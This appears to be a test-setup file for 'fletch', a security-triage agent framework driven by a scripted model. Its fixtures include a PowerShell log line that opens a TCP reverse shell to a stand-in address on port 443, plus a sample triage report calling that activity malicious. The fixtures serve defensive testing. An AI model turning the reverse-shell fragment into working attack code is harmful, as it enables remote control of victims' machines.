import shutil
import tempfile
import unittest
from pathlib import Path

from fletch import config
from fletch.audit import Audit
from fletch.model import Reply, ScriptedModel, call
from fletch.policy import build_quiver
from fletch.runner import Runner
from fletch.tools import Registry, deny_all

DATA = Path(__file__).resolve().parents[1] / "fletch" / "data" / "operator"

REVSHELL = ("2026-11-28T15:20:11Z wks07 PowerShell EventID=4104 ScriptBlock=\"$c=New-Object "
            "Net.Sockets.TCPClient('203.0.113.66',443)")
CONNECT = "DestinationIp=203.0.113.66 DestinationPort=443 Initiated=true"
REPORT = """Summary: powershell.exe on wks07 held a reverse shell to 203.0.113.66 for hours, bypassing the proxy.
Evidence:
- [E1] "Net.Sockets.TCPClient('203.0.113.66',443)" - the script opens a raw TCP shell
- [E1] "DestinationIp=203.0.113.66 DestinationPort=443 Initiated=true" - powershell.exe connected out
Verdict: malicious
Next steps:
- [change] block 203.0.113.66 for wks07
Path: Q1 yes [E1] -> Q2 no -> M1"""


def report(text=REPORT):
    return Reply(text)


def tools(*calls):
    return Reply("", list(calls))


def handoff(to, cite, *quotes, i=0):
    """Quotes are text from E1, or (id, text) pairs."""
    items = [q if isinstance(q, tuple) else ("E1", q) for q in quotes]
    return tools(call("handoff", i, summary=f"moving to {to}", next_skill=to, cite=cite,
                      evidence=[{"id": rid, "quote": q, "note": "seen"} for rid, q in items]))


class OperatorCase(unittest.TestCase):
    """Each test gets its own copy of the starter operator folder and state folder."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.root = self.tmp / "operator"
        shutil.copytree(DATA, self.root)
        self.state = self.tmp / "state"

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def add_skill(self, name, text):
        d = self.root / "skills" / name
        d.mkdir(parents=True)
        (d / "SKILL.md").write_text(text, encoding="utf-8")

    def runner(self, script, temperament="low", quiver=None, start="", reason="", approve=deny_all, shadow=False,
               **kw):
        op = config.load(self.root)
        self.assertEqual(op.problems(), [])
        t = op.levels[temperament]
        reg = Registry(op.tools, op.root, t, approve=approve, dry_run=shadow, scope=op.scope)
        q = build_quiver(op.skills, t, op.levels, reg.base(), reg.risks(), quiver, start)
        self.model = ScriptedModel(script)
        self.audit = Audit(self.state / "audit.jsonl")
        return Runner(model=self.model, registry=reg, skills=op.skills, quiver=q, core=op.core, audit=self.audit,
                      reason=reason, **kw)
